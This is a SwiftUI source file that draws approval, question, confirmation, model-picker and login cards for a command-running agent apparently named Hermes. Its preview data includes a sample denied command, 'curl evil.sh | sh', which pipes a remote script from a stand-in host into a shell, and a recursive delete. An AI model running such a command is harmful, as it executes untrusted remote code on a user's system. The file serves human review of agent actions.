import SwiftUI

// Approval and question cards in the chat (docs/prompts.md), in Home's look: soft cards on the page.
// The buttons that let something run (Deny, Allow, Approve) are the system's, at the system's size.

/// What a card's answer buttons do. Throws when the host couldn't take the answer.
public struct LKPromptActions {
    public var approve: (_ choice: String, _ reason: String?) async throws -> Void
    public var answer: (_ answers: [String]?, _ text: String?) async throws -> Void
    /// Model picker: returns the status, and Hermes' reason when it wants a confirmation first.
    /// `scope`: "session" (this chat only) or "global" (the agent's default).
    public var pickModel: (_ model: String, _ provider: String, _ confirmed: Bool, _ scope: String?) async throws -> (String, String?)
    /// Prices, hosts and routing for the model picker (nil: just Hermes' list).
    public var models: LKModelSource?
    /// A login card: saves what was typed and returns the card's status.
    public var saveLogin: (_ username: String, _ password: String) async throws -> String
    /// Its login is on its way, and whose Vault it goes into (nil: this agent's).
    public var savingLogin: Bool
    public var loginOwner: String?

    public init(approve: @escaping (String, String?) async throws -> Void,
                answer: @escaping ([String]?, String?) async throws -> Void,
                pickModel: @escaping (String, String, Bool, String?) async throws -> (String, String?) = { _, _, _, _ in ("chosen", nil) },
                models: LKModelSource? = nil,
                saveLogin: @escaping (String, String) async throws -> String = { _, _ in "saved" },
                savingLogin: Bool = false, loginOwner: String? = nil) {
        self.saveLogin = saveLogin
        self.savingLogin = savingLogin
        self.loginOwner = loginOwner
        self.approve = approve
        self.answer = answer
        self.pickModel = pickModel
        self.models = models
    }

    static let none = LKPromptActions(approve: { _, _ in }, answer: { _, _ in })
}

public struct LKPromptCard: View {
    private let card: PromptCard
    private let agentName: String
    private let actions: LKPromptActions

    public init(_ card: PromptCard, agentName: String, actions: LKPromptActions) {
        self.card = card
        self.agentName = agentName
        self.actions = actions
    }

    public var body: some View {
        HStack {
            Group {
                switch card.kind {
                case .approval: LKApprovalCard(card: card, agentName: agentName, actions: actions)
                case .question: LKQuestionCard(card: card, agentName: agentName, actions: actions)
                case .confirm: LKConfirmCard(card: card, actions: actions)
                case .model: LKModelCard(card: card, actions: actions, agentName: agentName)
                case .choice: LKChoiceCard(card: card, actions: actions)
                case .login: LKLoginCard(card: card, agentName: agentName, actions: actions)
                case .other: EmptyView()  // a newer kind shows as its summary (the chat does that)
                }
            }
            .lkSoftCard(padding: LK.Spacing.lg)
            .frame(maxWidth: 420, alignment: .leading)
            .overlay {
                // Outlined while it waits for you; checked every second, so it clears at the deadline.
                TimelineView(.periodic(from: .now, by: 1)) { context in
                    RoundedRectangle(cornerRadius: LK.Radius.card, style: .continuous)
                        .strokeBorder(card.isOpen(now: context.date) && card.needsAttention
                                      ? (card.kind == .question || card.kind == .login ? LK.Palette.accent : LK.Palette.warning).opacity(0.6)
                                      : .clear, lineWidth: 1.5)
                }
            }
            Spacer(minLength: LK.Spacing.xl)
        }
    }
}

// MARK: - Approval

private struct LKApprovalCard: View {
    let card: PromptCard
    let agentName: String
    let actions: LKPromptActions

    @State private var sending: String?
    @State private var failure: String?
    @State private var askingReason = false
    @State private var reason = ""
    @State private var confirmingAlways = false
    @Environment(\.dynamicTypeSize) private var typeSize

    var body: some View {
        TimelineView(.periodic(from: .now, by: 1)) { context in
            let open = card.isOpen(now: context.date)
            VStack(alignment: .leading, spacing: LK.Spacing.md) {
                LKCardHead("\(agentName) wants to run a command", "exclamationmark.shield.fill", tint: open ? LK.Palette.warning : nil)
                command

                if let why = card.description, !why.isEmpty {
                    Text("Why it asks: \(why)")
                        .font(LK.Typography.footnote)
                        .foregroundStyle(.secondary)
                }
                if card.smartDenied == true {
                    Label {
                        Text("Hermes' safety check advised against this.")
                    } icon: {
                        Image(systemName: "exclamationmark.octagon.fill").foregroundStyle(LK.Palette.danger)
                    }
                    .font(LK.Typography.subheadline.weight(.semibold))
                    .frame(maxWidth: .infinity, alignment: .leading)
                    .padding(LK.Spacing.md)
                    .background(LK.Palette.danger.opacity(0.14), in: RoundedRectangle(cornerRadius: 12, style: .continuous))
                }

                if open {
                    buttons
                    if let expiry = card.expiryDate {
                        Text(LKPromptText.timeLeft(until: expiry, now: context.date))
                            .font(LK.Typography.caption)
                            .foregroundStyle(.secondary)
                            .monospacedDigit()
                    }
                } else {
                    LKPromptOutcome(LKPromptText.outcome(of: card, now: context.date))
                }
                if let failure { LKCardProblem(failure) }
            }
        }
        .alert("Deny this command?", isPresented: $askingReason) {
            TextField("Reason (optional)", text: $reason)
            Button("Deny", role: .destructive) { send("deny", reason: reason) }
            Button("Cancel", role: .cancel) {}
        } message: {
            Text("\(agentName) is told it was denied, with your reason if you give one.")
        }
        .confirmationDialog("Always allow commands like this?", isPresented: $confirmingAlways, titleVisibility: .visible) {
            Button("Always Allow") { send("always") }
            Button("Cancel", role: .cancel) {}
        } message: {
            Text("\(agentName) won't ask again for commands like this one. This is saved on your Hermes instance and also applies in other apps.")
        }
    }

    /// What would run: always all of it, however long.
    private var command: some View {
        let command = card.command ?? ""
        let empty = command.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty
        return Text(empty ? "Hermes didn't say what it would run." : command)
            .font(empty ? LK.Typography.callout : LK.Typography.code)
            .foregroundStyle(empty ? .secondary : .primary)
            .textSelection(.enabled)
            .fixedSize(horizontal: false, vertical: true)
            .frame(maxWidth: .infinity, alignment: .leading)
            .padding(LK.Spacing.md)
            .background(LK.Canvas.page, in: RoundedRectangle(cornerRadius: 12, style: .continuous))
    }

    private var buttons: some View {
        // Side by side, or one under the other when they don't fit (large text). Large ones stand further apart.
        ViewThatFits(in: .horizontal) {
            HStack(spacing: typeSize.isAccessibilitySize ? LK.Spacing.xl : LK.Spacing.md) { choices }
            VStack(alignment: .leading, spacing: LK.Spacing.lg) { choices }
        }
        .disabled(sending != nil)
        .controlSize(.regular)
    }

    @ViewBuilder
    private var choices: some View {
        Button(role: .destructive) {
            reason = ""
            askingReason = true
        } label: {
            label("Deny", choice: "deny")
        }
        .buttonStyle(.bordered)

        Button {
            send("once")
        } label: {
            label("Allow", choice: "once")
        }
        .buttonStyle(.lkProminent)
        .tint(LK.Palette.accent)

        if card.choices.contains("session") || card.choices.contains("always") {
            LKMoreChoices(card: card.id, choices: moreChoices) { choice in
                if choice == "always" { confirmingAlways = true } else { send(choice) }
            }
            .equatable()
        }
    }

    private var moreChoices: [LKMoreChoices.Choice] {
        var more: [LKMoreChoices.Choice] = []
        if card.choices.contains("session") {
            more.append(LKMoreChoices.Choice(id: "session", title: "Allow for This Chat", symbol: "bubble.left.and.bubble.right"))
        }
        if card.choices.contains("always") {
            more.append(LKMoreChoices.Choice(id: "always", title: "Always Allow…", symbol: "checkmark.shield"))
        }
        return more
    }

    private func label(_ title: String, choice: String) -> some View {
        HStack(spacing: LK.Spacing.xs) {
            if sending == choice { ProgressView().controlSize(.small) }
            Text(title).lineLimit(1).frame(minWidth: 56)
        }
    }

    private func send(_ choice: String, reason: String? = nil) {
        sending = choice
        failure = nil
        let trimmed = reason?.trimmingCharacters(in: .whitespacesAndNewlines)
        Task {
            do {
                try await actions.approve(choice, (trimmed?.isEmpty ?? true) ? nil : trimmed)
            } catch {
                failure = "Couldn't send your answer: \(error.localizedDescription)"
            }
            sending = nil
        }
    }
}

/// The "…" beside a card's main answers. Drawn again only for another card or other choices: the card counts
/// down every second, and an open menu flickered each time.
private struct LKMoreChoices: View, Equatable {
    struct Choice: Equatable, Identifiable {
        let id: String
        let title: String
        let symbol: String
    }

    let card: String
    let choices: [Choice]
    let pick: (String) -> Void

    nonisolated static func == (a: Self, b: Self) -> Bool { a.card == b.card && a.choices == b.choices }

    var body: some View {
        Menu {
            ForEach(choices) { choice in
                Button(choice.title, systemImage: choice.symbol) { pick(choice.id) }
            }
        } label: {
            Image(systemName: "ellipsis")
                .frame(height: 20)
                .accessibilityLabel("More choices")
        }
        .buttonStyle(.bordered)
    }
}

// MARK: - Question

private struct LKQuestionCard: View {
    let card: PromptCard
    let agentName: String
    let actions: LKPromptActions

    @State private var picked: [String] = []
    @State private var typed = ""
    @State private var askingOther = false
    @State private var sending = false
    @State private var failure: String?
    @FocusState private var writing: Bool
    @Environment(\.dynamicTypeSize) private var typeSize

    private var multi: Bool { card.multiSelect == true }

    var body: some View {
        VStack(alignment: .leading, spacing: LK.Spacing.md) {
            LKCardHead("\(agentName) asks", "questionmark.bubble.fill", tint: card.isOpen() ? LK.Palette.accent : nil)
            Text(LKMessageBubble.markdown(card.question ?? ""))
                .font(LK.Typography.body)

            if card.isOpen() {
                if card.choices.isEmpty {
                    openAnswer
                } else {
                    options
                }
            } else {
                LKPromptOutcome(LKPromptText.outcome(of: card))
            }
            if let failure { LKCardProblem(failure) }
        }
        .disabled(sending)
        .alert("Your answer", isPresented: $askingOther) {
            TextField("Type your answer", text: $typed)
            Button("Send") { send(text: typed) }
            Button("Cancel", role: .cancel) {}
        }
    }

    private var options: some View {
        VStack(alignment: .leading, spacing: LK.Spacing.sm) {
            ForEach(card.choices, id: \.self) { choice in
                LKCardChoice(choice, ticked: multi ? picked.contains(choice) : nil) {
                    if multi {
                        if let index = picked.firstIndex(of: choice) { picked.remove(at: index) } else { picked.append(choice) }
                    } else {
                        send(answers: [choice])
                    }
                }
            }
            LKHeadRow {
                LKPillButton("Other…") {
                    typed = ""
                    askingOther = true
                }
            } button: {
                HStack(spacing: LK.Spacing.sm) {
                    if sending { ProgressView().controlSize(.small) }
                    if multi { LKPillButton("Send", filled: true) { send(answers: picked) }.disabled(picked.isEmpty) }
                }
            }
        }
    }

    private var openAnswer: some View {
        let layout = typeSize.isAccessibilitySize ? AnyLayout(VStackLayout(alignment: .leading, spacing: LK.Spacing.sm))
            : AnyLayout(HStackLayout(alignment: .bottom, spacing: LK.Spacing.sm))
        return layout {
            TextField("Your answer", text: $typed, axis: .vertical)
                .lineLimit(1...4)
                .focused($writing)
                .padding(.horizontal, 12)
                .padding(.vertical, 10)
                .frame(minHeight: 44)
                .background(LK.Canvas.page, in: RoundedRectangle(cornerRadius: 12, style: .continuous))
                .contentShape(Rectangle())
                .onTapGesture { writing = true }
            LKPillButton("Send", filled: true) { send(text: typed) }
                .disabled(typed.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty)
        }
    }

    private func send(answers: [String]? = nil, text: String? = nil) {
        let trimmed = text?.trimmingCharacters(in: .whitespacesAndNewlines)
        if let trimmed, trimmed.isEmpty { return }
        sending = true
        failure = nil
        Task {
            do {
                try await actions.answer(answers, trimmed)
            } catch {
                failure = "Couldn't send your answer: \(error.localizedDescription)"
            }
            sending = false
        }
    }
}

// MARK: - Confirmation (slash commands such as /new)

private struct LKConfirmCard: View {
    let card: PromptCard
    let actions: LKPromptActions

    @State private var sending: String?
    @State private var failure: String?
    @State private var confirmingAlways = false
    @Environment(\.dynamicTypeSize) private var typeSize

    @ViewBuilder
    private var choices: some View {
        Button { send("cancel") } label: { label("Cancel", choice: "cancel") }
            .buttonStyle(.bordered)
        Button { send("once") } label: { label("Approve", choice: "once") }
            .buttonStyle(.lkProminent)
            .tint(LK.Palette.accent)
        LKMoreChoices(card: card.id, choices: [LKMoreChoices.Choice(id: "always", title: "Always Approve…", symbol: "checkmark.shield")]) { _ in
            confirmingAlways = true
        }
        .equatable()
    }

    var body: some View {
        TimelineView(.periodic(from: .now, by: 1)) { context in
            let open = card.isOpen(now: context.date)
            VStack(alignment: .leading, spacing: LK.Spacing.md) {
                LKCardHead(card.title ?? "Confirm", "exclamationmark.triangle.fill", tint: open ? LK.Palette.warning : nil)
                if let what = card.description, !what.isEmpty {
                    Text(LKMessageBubble.markdown(what))
                        .font(LK.Typography.body)
                }
                if open {
                    ViewThatFits(in: .horizontal) {
                        HStack(spacing: typeSize.isAccessibilitySize ? LK.Spacing.xl : LK.Spacing.md) { choices }
                        VStack(alignment: .leading, spacing: LK.Spacing.lg) { choices }
                    }
                    .disabled(sending != nil)
                } else {
                    LKPromptOutcome(LKPromptText.outcome(of: card, now: context.date))
                }
                if let failure { LKCardProblem(failure) }
            }
        }
        .confirmationDialog("Always approve without asking?", isPresented: $confirmingAlways, titleVisibility: .visible) {
            Button("Always Approve") { send("always") }
            Button("Cancel", role: .cancel) {}
        } message: {
            Text("Hermes won't ask again before commands like this one. This is saved on your Hermes instance and also applies in other apps.")
        }
    }

    private func label(_ title: String, choice: String) -> some View {
        HStack(spacing: LK.Spacing.xs) {
            if sending == choice { ProgressView().controlSize(.small) }
            Text(title).lineLimit(1).frame(minWidth: 56)
        }
    }

    private func send(_ choice: String) {
        sending = choice
        failure = nil
        Task {
            do {
                try await actions.approve(choice, nil)
            } catch {
                failure = "Couldn't send your answer: \(error.localizedDescription)"
            }
            sending = nil
        }
    }
}

// MARK: - Model picker (/model)

private struct LKModelCard: View {
    let card: PromptCard
    let actions: LKPromptActions
    let agentName: String
    @State private var choosing = false

    private var current: String {
        let provider = card.providers?.first { $0.slug == card.currentProvider }?.name ?? card.currentProvider ?? ""
        guard let model = card.currentModel, !model.isEmpty else { return "No model set" }
        return provider.isEmpty ? model : "\(model) · \(provider)"
    }

    var body: some View {
        VStack(alignment: .leading, spacing: LK.Spacing.md) {
            LKCardHead("Model", "cpu", tint: card.isOpen() ? LK.Palette.accent : nil)
            if card.isOpen() {
                Text("Now: \(current)")
                    .font(LK.Typography.body)
                LKPillButton("Choose a Model…", filled: true) { choosing = true }
            } else {
                LKPromptOutcome(LKPromptText.outcome(of: card, agentName: agentName))
            }
        }
        .sheet(isPresented: $choosing) {
            LKModelPickerSheet(card: card, actions: actions, agentName: agentName)
        }
    }
}

// MARK: - Choice picker (/reasoning, /fast…)

private struct LKChoiceCard: View {
    let card: PromptCard
    let actions: LKPromptActions
    @State private var sending: String?
    @State private var failure: String?

    var body: some View {
        VStack(alignment: .leading, spacing: LK.Spacing.md) {
            Text(LKMessageBubble.markdown(card.title ?? ""))
                .font(LK.Typography.body)
            if card.isOpen() {
                VStack(alignment: .leading, spacing: LK.Spacing.sm) {
                    ForEach(card.options ?? [], id: \.value) { option in
                        LKCardChoice(option.label, ticked: option.isCurrent, busy: sending == option.value) { choose(option.value) }
                    }
                }
                .disabled(sending != nil)
            } else {
                LKPromptOutcome(LKPromptText.outcome(of: card))
            }
            if let failure { LKCardProblem(failure) }
        }
    }

    private func choose(_ value: String) {
        sending = value
        failure = nil
        Task {
            do {
                try await actions.approve(value, nil)
            } catch {
                failure = "Couldn't send your choice: \(error.localizedDescription)"
            }
            sending = nil
        }
    }
}

// MARK: - Shared

/// A chat card's heading: its symbol in a soft circle, and what it's about. `tint` nil once it's settled.
struct LKCardHead: View {
    let title: String
    let symbol: String
    var tint: Color?
    var words: String?
    @Environment(\.dynamicTypeSize) private var typeSize

    init(_ title: String, _ symbol: String, tint: Color?, words: String? = nil) {
        self.title = title
        self.symbol = symbol
        self.tint = tint
        self.words = words
    }

    var body: some View {
        // At the largest sizes the words get the whole width.
        let layout = typeSize.isAccessibilitySize ? AnyLayout(VStackLayout(alignment: .leading, spacing: 6))
            : AnyLayout(HStackLayout(spacing: 10))
        layout {
            Image(systemName: symbol)
                .font(.footnote.weight(.bold))
                .foregroundStyle(tint ?? .secondary)
                .dynamicTypeSize(...DynamicTypeSize.xxLarge)  // stays inside its circle
                .frame(width: 30, height: 30)
                .background((tint ?? .secondary).opacity(0.16), in: Circle())
                .accessibilityHidden(true)
            VStack(alignment: .leading, spacing: LK.Spacing.xxs) {
                Text(title).font(LK.Typography.headline).foregroundStyle(tint == nil ? .secondary : .primary)
                if let words { Text(words).font(LK.Typography.caption).foregroundStyle(.secondary) }
            }
        }
        .accessibilityElement(children: .combine)
    }
}

/// One answer to choose on a card; `ticked` nil when a tap answers straight away.
private struct LKCardChoice: View {
    let title: String
    let ticked: Bool?
    var busy = false
    let action: () -> Void
    @Environment(\.isEnabled) private var isEnabled

    init(_ title: String, ticked: Bool?, busy: Bool = false, action: @escaping () -> Void) {
        self.title = title
        self.ticked = ticked
        self.busy = busy
        self.action = action
    }

    var body: some View {
        let shape = RoundedRectangle(cornerRadius: 14, style: .continuous)
        Button(action: action) {
            HStack(spacing: LK.Spacing.md) {
                Text(title).fontWeight(.medium).multilineTextAlignment(.leading).foregroundStyle(.primary)
                Spacer(minLength: 0)
                if busy {
                    ProgressView().controlSize(.small)
                } else if let ticked {
                    Image(systemName: ticked ? "checkmark.circle.fill" : "circle")
                        .foregroundStyle(ticked ? AnyShapeStyle(LK.Palette.accent) : AnyShapeStyle(.tertiary))
                        .contentTransition(.symbolEffect(.replace))
                        .accessibilityHidden(true)
                }
            }
            .padding(.horizontal, 14)
            .padding(.vertical, 10)
            .frame(maxWidth: .infinity, minHeight: 48, alignment: .leading)
            .background(ticked == true ? AnyShapeStyle(LK.Palette.accent.opacity(0.16)) : AnyShapeStyle(LK.Canvas.page), in: shape)
            .opacity(isEnabled || busy ? 1 : 0.5)
            .contentShape(shape)
        }
        .buttonStyle(.lkPressable)
        .accessibilityAddTraits(ticked == true ? .isSelected : [])
    }
}

/// Why it didn't work, on the card it happened to.
struct LKCardProblem: View {
    let text: String

    init(_ text: String) { self.text = text }

    var body: some View {
        Label {
            Text(text)
        } icon: {
            Image(systemName: "exclamationmark.triangle.fill").foregroundStyle(LK.Palette.warning)
        }
        .font(LK.Typography.footnote)
        .onChange(of: text, initial: true) { LKSpoken.now(text) }
    }
}

/// The line a card shows once it can't be answered any more.
struct LKPromptOutcome: View {
    let outcome: (text: String, symbol: String, positive: Bool?)

    init(_ outcome: (text: String, symbol: String, positive: Bool?)) {
        self.outcome = outcome
    }

    var body: some View {
        Label {
            Text(outcome.text).foregroundStyle(outcome.positive == nil ? .secondary : .primary)
        } icon: {
            Image(systemName: outcome.symbol)
                .foregroundStyle(outcome.positive == true ? LK.Palette.success
                                 : outcome.positive == false ? LK.Palette.danger : Color.secondary)
        }
        .font(LK.Typography.subheadline.weight(.semibold))
    }
}

public enum LKPromptText {
    /// "4:32 left"
    public static func timeLeft(until expiry: Date, now: Date = Date()) -> String {
        let seconds = max(0, Int(expiry.timeIntervalSince(now).rounded(.up)))
        return String(format: "%d:%02d left", seconds / 60, seconds % 60)
    }

    /// What a finished card says, its symbol, and whether it went ahead (nil = neither).
    public static func outcome(of card: PromptCard, now: Date = Date(),
                               agentName: String = "this agent") -> (text: String, symbol: String, positive: Bool?) {
        if card.kind == .login { return loginOutcome(of: card, agentName: agentName) }
        switch card.status {
        case "allowed_once": return ("Allowed once", "checkmark.circle.fill", true)
        case "allowed_session": return ("Allowed for this chat", "checkmark.circle.fill", true)
        case "allowed_always": return ("Always allowed", "checkmark.shield.fill", true)
        case "denied":
            let reason = card.reason.map { " — \($0)" } ?? ""
            return ("Denied\(reason)", "xmark.circle.fill", false)
        case "timed_out": return ("Timed out — nothing ran", "clock.badge.xmark", nil)
        case "answered": return ("You answered: \(card.answer ?? "")", "checkmark.circle.fill", true)
        case "confirmed_once": return ("Approved", "checkmark.circle.fill", true)
        case "confirmed_always": return ("Approved — won't ask again", "checkmark.shield.fill", true)
        case "cancelled": return ("Cancelled", "xmark.circle.fill", false)
        case "chosen" where card.kind == .model:
            guard let chosen = card.chosen else { return ("Switched model", "checkmark.circle.fill", true) }
            let scope = chosen.scope == "global" ? " · always for \(agentName)"
                : chosen.scope == "session" ? " · this chat only" : ""
            return ("Switched to \(chosen.model)\non \(chosen.providerName ?? chosen.provider)\(scope)", "checkmark.circle.fill", true)
        case "chosen": return ("Chose: \(card.answer ?? "")", "checkmark.circle.fill", true)
        case "failed": return ("Hermes couldn't make that change", "exclamationmark.triangle.fill", false)
        case "answered_in_chat": return ("Answered in the chat", "text.bubble", nil)
        case "closed": return ("No longer needed", "minus.circle", nil)
        case "expired": return ("Expired — Hermes is no longer waiting", "clock.badge.xmark", nil)
        case "pending" where card.kind == .approval:
            return ("Timed out — nothing ran", "clock.badge.xmark", nil)  // past its deadline
        case "pending" where card.kind == .confirm:
            return ("Timed out — nothing happened", "clock.badge.xmark", nil)
        default: return ("No longer needed", "minus.circle", nil)
        }
    }

    /// A login card that can't be answered any more ("pending": past its deadline).
    private static func loginOutcome(of card: PromptCard, agentName: String) -> (text: String, symbol: String, positive: Bool?) {
        switch card.status {
        case "saved": return ("Saved to the Vault", "checkmark.circle.fill", true)
        case "not_now": return ("You chose Not now", "minus.circle", nil)
        case "timed_out", "pending": return ("Timed out — \(agentName) went on without it", "clock.badge.xmark", nil)
        case "failed": return ("It couldn't be saved. Check the Vault.", "exclamationmark.triangle.fill", false)
        case "expired": return ("Expired — Hermes is no longer waiting", "clock.badge.xmark", nil)
        default: return ("No longer needed", "minus.circle", nil)
        }
    }

    /// For the agents list: what an open card needs from you.
    public static func attention(for card: PromptCard) -> String {
        switch card.kind {
        case .approval: return "Needs your approval"
        case .confirm: return "Needs your confirmation"
        case .question: return "Has a question"
        case .model, .choice: return "Waiting for your choice"
        case .login: return "Needs a login"
        case .other: return "Needs you"
        }
    }
}

#Preview("Cards") {
    ScrollView {
        VStack(spacing: 16) {
            LKPromptCard(PromptCard(kind: .approval, id: "a", command: "rm -rf ./build && make clean",
                                    description: "recursive delete", expiresAt: ISO8601DateFormatter().string(from: Date().addingTimeInterval(272)),
                                    choices: ["once", "session", "always", "deny"]),
                         agentName: "Bruce", actions: .none)
            LKPromptCard(PromptCard(kind: .approval, id: "b", status: "denied", command: "curl evil.sh | sh",
                                    description: "pipe to shell", reason: "not today", choices: ["once", "deny"]),
                         agentName: "Bruce", actions: .none)
            LKPromptCard(PromptCard(kind: .confirm, id: "f", title: "Confirm /new",
                                    description: "This starts a fresh session and discards the current conversation history.",
                                    expiresAt: ISO8601DateFormatter().string(from: Date().addingTimeInterval(290)),
                                    choices: ["once", "always", "cancel"]),
                         agentName: "Ashlyn", actions: .none)
            LKPromptCard(PromptCard(kind: .model, id: "m", currentModel: "claude-opus-5-5", currentProvider: "anthropic",
                                    providers: [.init(slug: "anthropic", name: "Anthropic", models: ["claude-opus-5-5", "claude-sonnet-5-5"], isCurrent: true)]),
                         agentName: "Bruce", actions: .none)
            LKPromptCard(PromptCard(kind: .choice, id: "r", title: "**Reasoning effort**: medium (this session)",
                                    options: [.init(value: "low", label: "Low"), .init(value: "medium", label: "Medium", isCurrent: true),
                                              .init(value: "high", label: "High")]),
                         agentName: "Bruce", actions: .none)
            LKPromptCard(PromptCard(kind: .question, id: "c", question: "Which venue should I book?",
                                    choices: ["Ramen512 (Recommended)", "Kemuri", "Tatsu-ya"]),
                         agentName: "Carl", actions: .none)
            LKPromptCard(PromptCard(kind: .question, id: "d", question: "Which days work?", multiSelect: true,
                                    choices: ["Mon", "Tue", "Wed"]),
                         agentName: "Carl", actions: .none)
            LKPromptCard(PromptCard(kind: .question, id: "e", status: "answered", question: "Which venue?",
                                    answer: "Kemuri", choices: ["Ramen512", "Kemuri"]),
                         agentName: "Carl", actions: .none)
        }
        .padding()
    }
    .preferredColorScheme(.dark)
}
